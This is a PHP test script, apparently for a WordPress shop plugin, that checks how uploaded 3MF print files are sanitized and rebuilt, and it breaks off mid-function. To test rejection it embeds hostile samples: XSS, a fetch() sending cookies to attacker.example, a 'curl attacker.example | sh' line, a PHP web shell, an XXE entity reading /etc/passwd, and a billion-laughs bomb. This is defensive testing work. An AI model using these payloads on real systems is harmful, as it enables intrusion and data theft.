<?php
/**
 * Checks what the shop keeps of a shopper's upload: real 3MF files rebuild with the same geometry, the rebuilt file
 * holds only our three parts, and files carrying code are turned away or come out without it. A 3MF a slicer would
 * read differently is turned away, so what is kept prints as what was priced, and a rebuild stays inside its work
 * budget. STL files are rewritten from their triangles. Runs in the dev shop, with real 3MF files (or folders of them)
 * as arguments:
 *
 *   docker compose -f dev/compose.yaml run --rm --no-deps -v "$PWD/dev:/check:ro" -v /folder/of/3mf:/fixtures:ro wp php /check/check-uploads.php /fixtures
 *
 * Exits 1 when a check fails.
 */

require ( getenv( 'WP_ROOT' ) ? getenv( 'WP_ROOT' ) : '/var/www/html' ) . '/wp-load.php';
if ( ! function_exists( 'superslice_clean_3mf' ) ) {
	require_once WP_PLUGIN_DIR . '/superslice/includes/quote.php';
}

const CORE      = 'http://schemas.microsoft.com/3dmanufacturing/core/2015/02';
const TET_VERTS = '<vertex x="0" y="0" z="0"/><vertex x="10" y="0" z="0"/><vertex x="0" y="10" z="0"/><vertex x="0" y="0" z="10"/>';
const TET_TRIS  = '<triangle v1="0" v2="2" v3="1"/><triangle v1="0" v2="1" v3="3"/><triangle v1="1" v2="2" v3="3"/><triangle v1="0" v2="3" v3="2"/>';
const FIXED     = array( '3D/3dmodel.model', '[Content_Types].xml', '_rels/.rels' );

// A shop's own limits rather than the command line's 2 MB upload default, so big rebuilds aren't turned away as too big.
add_filter(
	'upload_size_limit',
	function () {
		return 100 * MB_IN_BYTES;
	}
);
ini_set( 'memory_limit', '512M' );

$failed   = 0;
$checks   = 0;
$warnings = array();

function check( $ok, $what ) {
	global $failed, $checks;
	++$checks;
	$failed += $ok ? 0 : 1;
	echo $ok ? 'PASS ' : 'FAIL ', $what, "\n";
}

function zip_bytes( array $parts ) {
	$path = tempnam( sys_get_temp_dir(), 'check' );
	$zip  = new ZipArchive();
	$zip->open( $path, ZipArchive::OVERWRITE );
	foreach ( $parts as $name => $bytes ) {
		$zip->addFromString( $name, $bytes );
	}
	$zip->close();
	$bytes = file_get_contents( $path );
	unlink( $path );
	return $bytes;
}

function parts_of( $bytes ) {
	$path = tempnam( sys_get_temp_dir(), 'check' );
	file_put_contents( $path, $bytes );
	$zip   = new ZipArchive();
	$parts = array();
	if ( true === $zip->open( $path ) ) {
		for ( $i = 0; $i < $zip->numFiles; $i++ ) {
			$parts[ $zip->getNameIndex( $i ) ] = $zip->getFromIndex( $i );
		}
		$zip->close();
	}
	unlink( $path );
	return $parts;
}

/** The rebuilt bytes, or false when turned away; $why gets the error code. */
function clean( $bytes, &$why = null ) {
	$path = tempnam( sys_get_temp_dir(), 'check' );
	file_put_contents( $path, $bytes );
	error_clear_last();
	$out  = superslice_clean_3mf( $path );
	$last = error_get_last();
	if ( $last ) {
		$GLOBALS['warnings'][] = $last['message'];
	}
	unlink( $path );
	$why = is_wp_error( $out ) ? $out->get_error_code() : '';
	return is_string( $out ) ? $out : false;
}

/** Vertices and triangles in every model part, counted by a plain search rather than the cleaner's reader. */
function counts( array $parts ) {
	$v = 0;
	$t = 0;
	foreach ( $parts as $name => $xml ) {
		if ( '.model' === substr( $name, -6 ) ) {
			$v += preg_match_all( '/<vertex\b/', $xml );
			$t += preg_match_all( '/<triangle\b/', $xml );
		}
	}
	return array( $v, $t );
}

function mesh( $verts = TET_VERTS, $tris = TET_TRIS ) {
	return '<mesh><vertices>' . $verts . '</vertices><triangles>' . $tris . '</triangles></mesh>';
}

function model( $resources, $build = '<item objectid="1"/>', $head = '', $prolog = '', $unit = 'millimeter' ) {
	return '<?xml version="1.0" encoding="UTF-8"?>' . $prolog . '<model unit="' . $unit . '" xml:lang="en-US" xmlns="' . CORE . '" xmlns:p="http://schemas.microsoft.com/3dmanufacturing/production/2015/06">' . $head . '<resources>' . $resources . '</resources><build>' . $build . '</build></model>';
}

function package( $model, array $more = array(), $rels = true ) {
	$parts = array(
		'[Content_Types].xml' => SUPERSLICE_3MF_FIXED['[Content_Types].xml'],
		'_rels/.rels'         => SUPERSLICE_3MF_FIXED['_rels/.rels'],
		'3D/3dmodel.model'    => $model,
	);
	if ( ! $rels ) {
		unset( $parts['_rels/.rels'] );
	}
	return zip_bytes( array_merge( $parts, $more ) );
}

function tet( $attrs = '' ) {
	return '<object id="1" type="model"' . $attrs . '>' . mesh() . '</object>';
}

/** A file that must rebuild: only our three parts, the expected counts, and the same parts when cleaned again. */
function rebuilds( $what, $in, $expect = null ) {
	$out = clean( $in );
	check( false !== $out, "$what: rebuilds" );
	if ( false === $out ) {
		return false;
	}
	$parts = parts_of( $out );
	$names = array_keys( $parts );
	sort( $names );
	check( FIXED === $names, "$what: the rebuilt zip holds only " . implode( ', ', FIXED ) );
	list( $v, $t ) = counts( $parts );
	list( $sv, $st ) = null === $expect ? counts( parts_of( $in ) ) : $expect;
	check( $v === $sv && $t === $st, "$what: $v vertices and $t triangles, as in the source ($sv, $st)" );
	$again = clean( $out );
	check( false !== $again && parts_of( $again ) === $parts, "$what: cleaning the rebuilt file gives the same parts back" );
	check( ! superslice_has_code( $out ) && ! superslice_has_code( implode( "\n", $parts ) ), "$what: no code in the rebuilt bytes or its parts" );
	return $parts;
}

function turned_away( $what, $in, $code = 'wrong_type' ) {
	$out = clean( $in, $why );
	check( false === $out && $code === $why, "$what: turned away ($why)" );
}

/** A file carrying code: turned away, or rebuilt with none of $needles in the zip or in any part unzipped. */
function inert( $what, $in, array $needles ) {
	$out = clean( $in );
	if ( false === $out ) {
		check( true, "$what: turned away" );
		return;
	}
	$text  = implode( "\n", parts_of( $out ) );
	$found = array_filter( $needles, function ( $n ) use ( $out, $text ) {
		return false !== stripos( $out, $n ) || false !== stripos( $text, $n );
	} );
	check( ! superslice_has_code( $out ) && ! superslice_has_code( $text ) && ! $found, "$what: rebuilt without it" . ( $found ? ' (found: ' . implode( ' | ', $found ) . ')' : '' ) );
}

/* Real files from slicers. */

$files = array();
foreach ( array_slice( $argv, 1 ) as $arg ) {
	$files = array_merge( $files, is_dir( $arg ) ? glob( rtrim( $arg, '/' ) . '/*.3mf' ) : array( $arg ) );
}
check( (bool) $files, count( $files ) . ' real 3MF files given' );
foreach ( $files as $file ) {
	rebuilds( basename( $file ) . ' (' . round( filesize( $file ) / 1024 ) . ' KB)', file_get_contents( $file ) );
}

/* Hand-written files that must rebuild. */

rebuilds( 'minimal 3MF', package( model( tet() ) ) );
rebuilds( 'minimal 3MF with no _rels/.rels', package( model( tet() ), array(), false ) );
rebuilds(
	'PrusaSlicer-style single model part',
	package(
		model(
			tet( ' xmlns:slic3rpe="http://schemas.slic3r.org/3mf/2017/06" slic3rpe:mmu_segmentation="x"' ) . '<object id="2" type="model">' . mesh() . '</object>',
			'<item objectid="1" transform="1 0 0 0 1 0 0 0 1 20 20 0" printable="1"/><item objectid="2" transform="1 0 0 0 1 0 0 0 1 40 20 0"/>',
			'<metadata name="slic3rpe:Version3mf">1</metadata><metadata name="Application">PrusaSlicer-2.9.0</metadata>'
		),
		array( 'Metadata/Slic3r_PE.config' => '; layer_height = 0.2', 'Metadata/Slic3r_PE_model.config' => '<config><object id="1"/></config>', 'Metadata/thumbnail.png' => "\x89PNG\r\n\x1a\n" )
	)
);
$bambu_root = '<object id="2" type="model"><components><component p:path="/3D/Objects/My Part (v2) ü.stl_1.model" objectid="1" transform="1 0 0 0 1 0 0 0 1 0 0 0"/></components></object>'
	. '<object id="3" type="model"><components><component p:path="/3D/Objects/My Part (v2) ü.stl_1.model" objectid="1"/><component objectid="2" transform="2 0 0 0 2 0 0 0 2 1e-7 -1.5E+2 .5"/></components></object>';
$parts      = rebuilds(
	'Bambu-style components over parts, one mesh used twice',
	package(
		model( $bambu_root, '<item objectid="3" transform="1 0 0 0 1 0 0 0 1 128 128 0"/>' ),
		array(
			'3D/Objects/My Part (v2) ü.stl_1.model' => model( tet(), '' ),
			'3D/Objects/unused.model'               => model( '<object id="1" type="model">' . mesh( TET_VERTS . '<vertex x="1" y="1" z="1"/>' ) . '</object>', '' ),
		)
	),
	array( 4, 4 )
);
check( $parts && false !== strpos( $parts['3D/3dmodel.model'], '<object id="1" type="model"><mesh>' ) && false !== strpos( $parts['3D/3dmodel.model'], '<component objectid="1"/><component objectid="2" transform="2 0 0 0 2 0 0 0 2 1e-7 -1.5E+2 .5"/>' ), 'Bambu-style: the shared mesh is written once, objects are renumbered after what they use, numbers are kept as written' );
$parts = rebuilds( 'unit and type outside the lists', package( model( '<object id="1" type="banana">' . mesh() . '</object>', '<item objectid="1"/>', '', '', 'parsec' ) ) );
check( $parts && false !== strpos( $parts['3D/3dmodel.model'], 'unit="millimeter"' ) && false !== strpos( $parts['3D/3dmodel.model'], 'type="model"' ), 'unit and type outside the lists fall back to millimeter and model' );
$parts = rebuilds( 'inch file with a support object', package( model( tet( '' ) . '<object id="2" type="support">' . mesh() . '</object>', '<item objectid="1"/><item objectid="2"/>', '', '', 'inch' ) ) );
check( $parts && false !== strpos( $parts['3D/3dmodel.model'], 'unit="inch"' ) && false !== strpos( $parts['3D/3dmodel.model'], 'type="support"' ), 'inch and support are kept' );

/* Code in the file: as extra parts, and in every place the model's XML can carry text. */

$samples = array(
	'json'  => array( '<img src=x onerror=alert(1)>', 'onerror' ),
	'txt'   => array( 'fetch("https://attacker.example/x?c="+document.cookie)', 'fetch(' ),
	'asp'   => array( '<% Response.Write("owned") %>', 'Response.Write' ),
	'shtml' => array( '<!--#exec cmd="id" -->', '#exec' ),
	'sh'    => array( "#!/bin/sh\ncurl attacker.example | sh", '#!/bin/sh' ),
	'php'   => array( 'system($_GET["c"]);', 'system(' ),
);
foreach ( $samples as $ext => $s ) {
	list( $raw, $token ) = $s;
	$e       = htmlspecialchars( $raw, ENT_QUOTES | ENT_XML1 );
	$needles = array( $raw, $e, $token );
	$label   = '"' . str_replace( "\n", '\n', $raw ) . '"';
	inert( "$label as Metadata/evil.$ext", package( model( tet() ), array( "Metadata/evil.$ext" => $raw, "3D/evil.$ext.model" => $raw ) ), $needles );
	$places = array(
		'an object attribute'       => model( tet( ' name="' . $e . '"' ) ),
		'a vertex attribute'        => model( '<object id="1" type="model">' . mesh( str_replace( '<vertex x="0" y="0" z="0"/>', '<vertex x="0" y="0" z="0" note="' . $e . '"/>', TET_VERTS ) ) . '</object>' ),
		'metadata text'             => model( tet(), '<item objectid="1"/>', '<metadata name="Title">' . $e . '</metadata>' ),
		'a comment'                 => model( tet(), '<item objectid="1"/>', '<!-- ' . $raw . ' -->' ),
		'a processing instruction'  => model( tet(), '<item objectid="1"/>', '<?evil ' . $raw . ' ?>' ),
		'CDATA'                     => model( tet(), '<item objectid="1"/>', '<metadata name="Description"><![CDATA[' . $raw . ']]></metadata>' ),
		'an element of another kind' => model( '<object id="1" type="model"><x:note xmlns:x="urn:x">' . $e . '</x:note>' . mesh() . '</object>' ),
		'the object type'           => model( '<object id="1" type="' . $e . '">' . mesh() . '</object>' ),
		'the model unit'            => model( tet(), '<item objectid="1"/>', '', '', $e ),
		'a coordinate'              => model( '<object id="1" type="model">' . mesh( str_replace( 'x="10"', 'x="' . $e . '"', TET_VERTS ) ) . '</object>' ),
		'a build transform'         => model( tet(), '<item objectid="1" transform="' . $e . '"/>' ),
		'a component path'          => model( tet() . '<object id="2" type="model"><components><component p:path="' . $e . '" objectid="1"/></components></object>', '<item objectid="2"/>' ),
	);
	foreach ( $places as $where => $xml ) {
		inert( "$label in $where", package( $xml ), $needles );
	}
}
$php = '<?php system($_GET["c"]); ?>';
inert( 'a <?php ?> processing instruction in the model', package( model( tet(), '<item objectid="1"/>', $php ) ), array( $php, 'system(' ) );
inert( 'a referenced part that is PHP', package( model( tet() . '<object id="2" type="model"><components><component p:path="/3D/x.model" objectid="1"/></components></object>', '<item objectid="2"/>' ), array( '3D/x.model' => $php ) ), array( $php, 'system(' ) );
$zip = package( model( tet() ) );
inert( 'PHP before the zip', $php . $zip, array( $php, 'system(' ) );
inert( 'PHP after the zip', $zip . $php, array( $php, 'system(' ) );
inert( 'PHP in the zip comment', substr( $zip, 0, -2 ) . pack( 'v', strlen( $php ) ) . $php, array( $php, 'system(' ) );
turned_away( 'a PHP file named .3mf', $php );
turned_away( 'an empty file', '' );

/* Files the cleaner must not try to rebuild. */

$xxe = '<!DOCTYPE model [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>';
turned_away( 'an external entity (XXE)', package( model( tet(), '<item objectid="1"/>', '<metadata name="Title">&xxe;</metadata>', $xxe ) ) );
$lol = '<!DOCTYPE model [<!ENTITY a "lollollollollol"><!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;"><!ENTITY c "&b;&b;&b;&b;&b;&b;&b;&b;&b;&b;"><!ENTITY d "&c;&c;&c;&c;&c;&c;&c;&c;&c;&c;"><!ENTITY e "&d;&d;&d;&d;&d;&d;&d;&d;&d;&d;"><!ENTITY f "&e;&e;&e;&e;&e;&e;&e;&e;&e;&e;"><!ENTITY g "&f;&f;&f;&f;&f;&f;&f;&f;&f;&f;"><!ENTITY h "&g;&g;&g;&g;&g;&g;&g;&g;&g;&g;"><!ENTITY i "&h;&h;&h;&h;&h;&h;&h;&h;&h;&h;">]>';
turned_away( 'billion laughs', package( model( tet(), '<item objectid="1"/>', '<metadata name="Title">&i;</metadata>', $lol ) ) );
turned_away( 'a plain DOCTYPE', package( model( tet(), '<item objectid="1"/>', '', '<!DOCTYPE model>' ) ) );
inert( 'an XXE in _rels/.rels, which is then skipped for 3D/3dmodel.model', package( model( tet() ), array( '_rels/.rels' => '<?xml version="1.0"?>' . $xxe . '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Target="&xxe;" Id="r" Type="http://schemas.microsoft.com/3dmanufacturing/2013/01/3dmodel"/></Relationships>' ) ), array( 'root:x:0:0', '/etc/passwd' ) );
turned_away( 'a component cycle', package( model( '<object id="1" type="model"><components><component objectid="2"/></components></object><object id="2" type="model"><components><component objectid="1"/></components></object>' ) ) );
turned_away( 'an object made of itself', package( model( '<object id="1" type="model"><components><component objectid="1"/></components></object>' ) ) );
turned_away( 'a build item for a missing object', package( model( tet(), '<item objectid="9"/>' ) ) );
turned_away( 'a component of a missing object', package( model( tet() . '<object id="2" type="model"><components><component objectid="7"/></components></object>', '<item objectid="2"/>' ) ) );
turned_away( 'a triangle past the last vertex', package( model( '<object id="1" type="model">' . mesh( TET_VERTS, TET_TRIS . '<triangle v1="0" v2="1" v3="4"/>' ) . '</object>' ) ) );
turned_away( 'a negative triangle index', package( model( '<object id="1" type="model">' . mesh( TET_VERTS, TET_TRIS . '<triangle v1="0" v2="1" v3="-1"/>' ) . '</object>' ) ) );
foreach ( array( 'NaN', 'INF', '-INF', '0x1A', '1e999', '', ' 1', '1,5' ) as $n ) {
	turned_away( "coordinate \"$n\"", package( model( '<object id="1" type="model">' . mesh( str_replace( 'x="10"', 'x="' . $n . '"', TET_VERTS ) ) . '</object>' ) ) );
}
turned_away( 'a transform of 11 numbers', package( model( tet(), '<item objectid="1" transform="1 0 0 0 1 0 0 0 1 0 0"/>' ) ) );
$objects = array( '3D/Objects/o.model' => model( tet(), '' ) );
foreach ( array( '/3D/../3D/Objects/o.model', '../3D/Objects/o.model', '/3D/Objects/missing.model', '/3D/Objects/o.stl', "/3D/Objects/o\x01.model" ) as $p ) {
	turned_away( "component path \"$p\"", package( model( '<object id="2" type="model"><components><component p:path="' . htmlspecialchars( $p, ENT_XML1 ) . '" objectid="1"/></components></object>', '<item objectid="2"/>' ), $objects ) );
}
turned_away( 'an object with a mesh and components', package( model( '<object id="1" type="model">' . mesh() . '<components><component objectid="1"/></components></object>' ) ) );
turned_away( 'an empty object', package( model( '<object id="1" type="model"/>' ) ) );
turned_away( 'an object with nothing in it', package( model( '<object id="1" type="model"></object>' ) ) );
turned_away( 'two objects with one id', package( model( tet() . tet() ) ) );
turned_away( 'an empty build', package( model( tet(), '' ) ) );
turned_away( 'a mesh with no triangles', package( model( '<object id="1" type="model">' . mesh( TET_VERTS, '' ) . '</object>' ) ) );
turned_away( 'a vertex after a triangle', package( model( '<object id="1" type="model"><mesh><vertices>' . TET_VERTS . '</vertices><triangles>' . TET_TRIS . '</triangles><vertices><vertex x="1" y="1" z="1"/></vertices></mesh></object>' ) ) );
turned_away( 'a zip with no model part', zip_bytes( array( 'Metadata/x.txt' => 'hi' ) ) );
turned_away( 'broken XML', package( substr( model( tet() ), 0, -20 ) ) );
turned_away( SUPERSLICE_3MF_SHAPES . ' build items and one object', package( model( tet(), str_repeat( '<item objectid="1"/>', SUPERSLICE_3MF_SHAPES ) ) ) );

/* Read the way slicers read it, so what is kept is what was priced: anything read differently is turned away. */

const CUBE_VERTS = '<vertex x="0" y="0" z="0"/><vertex x="100" y="0" z="0"/><vertex x="0" y="100" z="0"/><vertex x="100" y="100" z="0"/><vertex x="0" y="0" z="100"/><vertex x="100" y="0" z="100"/><vertex x="0" y="100" z="100"/><vertex x="100" y="100" z="100"/>';
const CUBE_TRIS  = '<triangle v1="0" v2="2" v3="1"/><triangle v1="1" v2="2" v3="3"/><triangle v1="4" v2="5" v3="6"/><triangle v1="5" v2="7" v3="6"/><triangle v1="0" v2="1" v3="4"/><triangle v1="1" v2="5" v3="4"/><triangle v1="2" v2="6" v3="3"/><triangle v1="3" v2="6" v3="7"/><triangle v1="0" v2="4" v3="2"/><triangle v1="2" v2="4" v3="6"/><triangle v1="1" v2="3" v3="5"/><triangle v1="3" v2="7" v3="5"/>';

function cube( $id = 2 ) {
	return '<object id="' . $id . '" type="model">' . mesh( CUBE_VERTS, CUBE_TRIS ) . '</object>';
}

/** A Bambu-style 3MF: the root builds object 2 from object 1 of a second part, which holds $sub. */
function bambu( $sub, array $more = array(), $root_unit = 'millimeter' ) {
	$root = model( '<object id="2" type="model"><components><component p:path="/3D/Objects/object_1.model" objectid="1"/></components></object>', '<item objectid="2"/>', '', '', $root_unit );
	return package( $root, array_merge( array( '3D/Objects/object_1.model' => $sub ), $more ) );
}

/** $zip with a field of part $name set to $value, at offset $central in its central directory entry and $local in its local header. */
function patch( $zip, $name, $central, $local, $value ) {
	foreach ( array( "PK\x01\x02" => array( 46, 28, $central ), "PK\x03\x04" => array( 30, 26, $local ) ) as $sig => $at ) {
		for ( $o = strpos( $zip, $sig ); false !== $o; $o = strpos( $zip, $sig, $o + 4 ) ) {
			if ( substr( $zip, $o + $at[0], unpack( 'v', substr( $zip, $o + $at[1], 2 ) )[1] ) === $name ) {
				$zip = substr_replace( $zip, $value, $o + $at[2], strlen( $value ) );
			}
		}
	}
	return $zip;
}

$xmlns_core = ' xmlns:c="' . CORE . '"';
turned_away( 'a core object and item under a prefix', package( str_replace( '<resources>', '<resources><c:object' . $xmlns_core . ' id="2" type="model">' . str_replace( '<', '<c:', str_replace( '</', '</c:', mesh( CUBE_VERTS, CUBE_TRIS ) ) ) . '</c:object>', model( tet(), '<item objectid="1"/><c:item' . $xmlns_core . ' objectid="2"/>' ) ) ) );
turned_away( 'a vertex in another namespace', package( model( '<object id="1" type="model">' . mesh( TET_VERTS . '<vertex xmlns="urn:x" x="100" y="100" z="100"/>' ) . '</object>' ) ) );
turned_away( 'a core build item under the root\'s own prefix', package( model( tet(), '<c:item' . $xmlns_core . ' objectid="1"/>' ) ) );
turned_away( 'a part in inches under a millimetre root', bambu( model( tet(), '', '', '', 'inch' ) ) );
rebuilds( 'Bambu-style, the root and part both in inches', bambu( model( tet(), '', '', '', 'inch' ), array(), 'inch' ), array( 4, 4 ) );
turned_away( 'a part in millimetres under an inch root', bambu( model( tet(), '' ), array(), 'inch' ) );
turned_away( 'a part in microns under a millimetre root', bambu( model( tet(), '', '', '', 'micron' ) ) );
$parts = rebuilds( 'a build item marked printable="0"', package( model( tet() . cube(), '<item objectid="1" printable="1"/><item objectid="2" printable="0"/>' ) ), array( 4, 4 ) );
check( $parts && 1 === substr_count( $parts['3D/3dmodel.model'], '<item ' ), 'printable="0": its item is left out, as slicers leave it out' );
turned_away( 'only a build item marked printable="0"', package( model( tet(), '<item objectid="1" printable="0"/>' ) ) );
foreach ( array( 'true', 'false', '2', ' 1' ) as $p ) {
	turned_away( "printable=\"$p\", which slicers read differently", package( model( tet(), '<item objectid="1" printable="' . $p . '"/>' ) ) );
}
turned_away( 'a build item in a part other than the root', bambu( model( tet(), '<item objectid="1"/>' ) ) );
turned_away( 'a model part nothing links to, with its own build', package( model( tet() ), array( '3D/Objects/extra.model' => model( cube( 1 ) ) ) ) );
rebuilds( 'an empty model part nothing links to, as Bambu Studio writes them', package( model( tet() ), array( '3D/Objects/object_9.model' => model( '', '' ) ) ), array( 4, 4 ) );
turned_away( '_rels/.rels naming another root, next to 3D/3dmodel.model', package( model( tet() ), array( '_rels/.rels' => str_replace( '/3D/3dmodel.model', '/3D/other.model', SUPERSLICE_3MF_FIXED['_rels/.rels'] ), '3D/other.model' => model( cube( 1 ) ) ) ) );
turned_away( 'no 3D/3dmodel.model, with _rels/.rels naming another root', zip_bytes( array( '_rels/.rels' => str_replace( '/3D/3dmodel.model', '/3D/other.model', SUPERSLICE_3MF_FIXED['_rels/.rels'] ), '3D/other.model' => model( tet() ) ) ) );

$prusa = function ( $volume ) {
	return '<?xml version="1.0" encoding="UTF-8"?><config><object id="1" instances_count="1"><volume firstid="0" lastid="3">' . $volume . '</volume></object></config>';
};
foreach ( array( 'NegativeVolume', 'ParameterModifier', 'SupportBlocker', 'SupportEnforcer' ) as $type ) {
	turned_away( "a PrusaSlicer $type volume", package( model( tet() ), array( 'Metadata/Slic3r_PE_model.config' => $prusa( '<metadata type="volume" key="volume_type" value="' . $type . '"/>' ) ) ), '3mf_parts' );
}
turned_away( 'an older PrusaSlicer modifier volume', package( model( tet() ), array( 'Metadata/Slic3r_PE_model.config' => $prusa( '<metadata type="volume" key="modifier" value="1"/>' ) ) ), '3mf_parts' );
turned_away( 'a PrusaSlicer modifier in a settings part named in other case', package( model( tet() ), array( 'metadata/slic3r_pe_model.config' => $prusa( '<metadata type="volume" key="volume_type" value="ParameterModifier"/>' ) ) ), '3mf_parts' );
rebuilds( 'a PrusaSlicer model part volume', package( model( tet() ), array( 'Metadata/Slic3r_PE_model.config' => $prusa( '<metadata type="volume" key="volume_type" value="ModelPart"/><metadata type="volume" key="modifier" value="0"/>' ) ) ), array( 4, 4 ) );
$bambu_config = function ( $subtype ) {
	return '<?xml version="1.0" encoding="UTF-8"?><config><object id="2"><part id="1" subtype="normal_part"/><part id="2" subtype="' . $subtype . '"><metadata key="name" value="b"/></part></object></config>';
};
foreach ( array( 'modifier_part', 'negative_part', 'support_blocker', 'support_enforcer', 'something_new' ) as $subtype ) {
	turned_away( "a Bambu Studio $subtype", bambu( model( tet(), '' ), array( 'Metadata/model_settings.config' => $bambu_config( $subtype ) ) ), '3mf_parts' );
}
rebuilds( 'Bambu Studio normal parts', bambu( model( tet(), '' ), array( 'Metadata/model_settings.config' => $bambu_config( 'normal_part' ) ) ), array( 4, 4 ) );
turned_away( 'a settings part that isn\'t XML', bambu( model( tet(), '' ), array( 'Metadata/model_settings.config' => '{"not": "xml"}' ) ) );
$painted = function ( $attr ) {
	return model( '<object id="1" type="model">' . mesh( TET_VERTS, '<triangle v1="0" v2="2" v3="1" ' . $attr . '/>' . substr( TET_TRIS, strlen( '<triangle v1="0" v2="2" v3="1"/>' ) ) ) . '</object>' );
};
turned_away( 'a Bambu Studio face painted filament 2', package( $painted( 'paint_color="8"' ) ), '3mf_colours' );
turned_away( 'a PrusaSlicer face painted filament 2', package( $painted( 'xmlns:slic3rpe="http://schemas.slic3r.org/3mf/2017/06" slic3rpe:mmu_segmentation="8"' ) ), '3mf_colours' );
rebuilds( 'faces painted the first filament', package( $painted( 'paint_color="4" xmlns:slic3rpe="http://schemas.slic3r.org/3mf/2017/06" slic3rpe:mmu_segmentation=""' ) ), array( 4, 4 ) );
turned_away( 'a Bambu Studio part on filament 2', bambu( model( tet(), '' ), array( 'Metadata/model_settings.config' => '<?xml version="1.0" encoding="UTF-8"?><config><object id="2"><metadata key="extruder" value="1"/><part id="1" subtype="normal_part"><metadata key="extruder" value="02"/></part></object></config>' ) ), '3mf_colours' );
turned_away( 'a PrusaSlicer volume on filament 3', package( model( tet() ), array( 'Metadata/Slic3r_PE_model.config' => $prusa( '<metadata type="volume" key="volume_type" value="ModelPart"/><metadata type="volume" key="extruder" value="3"/>' ) ) ), '3mf_colours' );
rebuilds( 'a Bambu Studio part on filament 1', bambu( model( tet(), '' ), array( 'Metadata/model_settings.config' => '<?xml version="1.0" encoding="UTF-8"?><config><object id="2"><metadata key="extruder" value="1"/><part id="1" subtype="normal_part"/></object></config>' ) ), array( 4, 4 ) );

$dup = patch( package( model( tet() ), array( '3D/3dmodel.modeX' => model( cube( 1 ) ) ) ), '3D/3dmodel.modeX', 46, 30, '3D/3dmodel.model' );
turned_away( 'two parts named 3D/3dmodel.model', $dup );
turned_away( '3D/3DModel.model next to 3D/3dmodel.model', package( model( tet() ), array( '3D/3DModel.model' => model( cube( 1 ) ) ) ) );
turned_away( '3D\\3dmodel.model next to 3D/3dmodel.model', package( model( tet() ), array( "3D\\3dmodel.model" => model( cube( 1 ) ) ) ) );
turned_away( 'Metadata\\Slic3r_PE_model.config next to Metadata/Slic3r_PE_model.config', package( model( tet() ), array( 'Metadata/Slic3r_PE_model.config' => $prusa( '' ), "Metadata\\Slic3r_PE_model.config" => $prusa( '' ) ) ) );
$long = '3D/Objects/' . str_repeat( 'a', 5000 ) . '.model';
turned_away( 'a component path of 5000 characters', package( model( tet() . '<object id="2" type="model"><components><component p:path="/' . $long . '" objectid="1"/></components></object>', '<item objectid="2"/>' ), array( $long => model( tet(), '' ) ) ) );
turned_away( 'a part checksum that doesn\'t match', patch( package( model( tet() ) ), '3D/3dmodel.model', 16, 14, pack( 'V', 0x12345678 ) ) );
turned_away( 'a part packed with a method libzip can\'t unzip', patch( package( model( tet() ) ), '3D/3dmodel.model', 10, 8, pack( 'v', 97 ) ) );
$parts = rebuilds( 'numbers in every form the 3MF spec allows', package( model( '<object id="1" type="model">' . mesh( '<vertex x="-0" y="+.5" z="00010.5000"/><vertex x="1e-7" y="-1.5E+2" z="1."/><vertex x="0" y="10" z="0"/><vertex x="0" y="0" z="10"/>' ) . '</object>' ) ) );
check( $parts && false !== strpos( $parts['3D/3dmodel.model'], '<vertex x="-0" y="+.5" z="00010.5000"/><vertex x="1e-7" y="-1.5E+2" z="1."/>' ), 'numbers are kept as written, so serialize_precision or a locale can\'t change them' );
turned_away( 'a coordinate of 33 characters', package( model( '<object id="1" type="model">' . mesh( str_replace( 'x="10"', 'x="1.' . str_repeat( '0', 31 ) . '"', TET_VERTS ) ) . '</object>' ) ) );

/* Deflated numbers that happen to spell code or a zip end record: packed again rather than turned away. */

/** A UV sphere of radius $r with $n rings, numbers written as a slicer would. */
function sphere( $r, $n ) {
	$cols = 2 * $n;
	$v    = '<vertex x="0" y="0" z="' . wp_json_encode( round( $r, 6 ) ) . '"/>';
	for ( $i = 1; $i < $n; $i++ ) {
		for ( $j = 0; $j < $cols; $j++ ) {
			$th = M_PI * $i / $n;
			$ph = 2 * M_PI * $j / $cols;
			$v .= '<vertex x="' . wp_json_encode( round( $r * sin( $th ) * cos( $ph ), 6 ) ) . '" y="' . wp_json_encode( round( $r * sin( $th ) * sin( $ph ), 6 ) ) . '" z="' . wp_json_encode( round( $r * cos( $th ), 6 ) ) . '"/>';
		}
	}
	$v  .= '<vertex x="0" y="0" z="' . wp_json_encode( round( -$r, 6 ) ) . '"/>';
	$at  = function ( $i, $j ) use ( $cols ) {
		return 1 + ( $i - 1 ) * $cols + ( $j % $cols );
	};
	$tri = function ( $a, $b, $c ) {
		return '<triangle v1="' . $a . '" v2="' . $b . '" v3="' . $c . '"/>';
	};
	$t   = '';
	for ( $j = 0; $j < $cols; $j++ ) {
		$t .= $tri( 0, $at( 1, $j ), $at( 1, $j + 1 ) );
	}
	for ( $i = 1; $i < $n - 1; $i++ ) {
		for ( $j = 0; $j < $cols; $j++ ) {
			$t .= $tri( $at( $i, $j ), $at( $i + 1, $j ), $at( $i, $j + 1 ) ) . $tri( $at( $i, $j + 1 ), $at( $i + 1, $j ), $at( $i + 1, $j + 1 ) );
		}
	}
	for ( $j = 0; $j < $cols; $j++ ) {
		$t .= $tri( 1 + ( $n - 1 ) * $cols, $at( $n - 1, $j + 1 ), $at( $n - 1, $j ) );
	}
	return '<?xml version="1.0" encoding="UTF-8"?>' . "\n" . '<model unit="millimeter" xml:lang="en-US" xmlns="' . CORE . '"><resources><object id="1" type="model"><mesh><vertices>' . $v . '</vertices><triangles>' . $t . '</triangles></mesh></object></resources><build><item objectid="1"/></build></model>';
}

foreach ( array( 200018, 400290 ) as $seed ) {
	$xml   = sphere( 40 + $seed * 0.000137, 500 );
	$model = tempnam( sys_get_temp_dir(), 'check' );
	$out   = tempnam( sys_get_temp_dir(), 'check' );
	file_put_contents( $model, $xml );
	$fast  = superslice_3mf_pack( $model, $out, 1 );
	$trips = is_string( $fast ) && ( superslice_has_code( $fast ) || strlen( $fast ) - 22 !== strpos( $fast, "PK\x05\x06" ) );
	unlink( $model );
	unlink( $out );
	$parts = rebuilds( "sphere seed $seed, whose level 1 pack " . ( $trips ? 'trips' : "doesn't trip" ) . ' the guard on this zlib', package( $xml ) );
	check( $parts && $parts['3D/3dmodel.model'] === $xml, "sphere seed $seed: the rebuilt model is the source's, byte for byte" );
}

/* The work a rebuild does is bounded, however small the upload. */

/** A 3MF whose root model holds a tetrahedron, then $count copies of $chunk, streamed so it never sits in memory whole. */
function padded( $chunk, $count ) {
	$xml = tempnam( sys_get_temp_dir(), 'check' );
	$fh  = fopen( $xml, 'wb' );
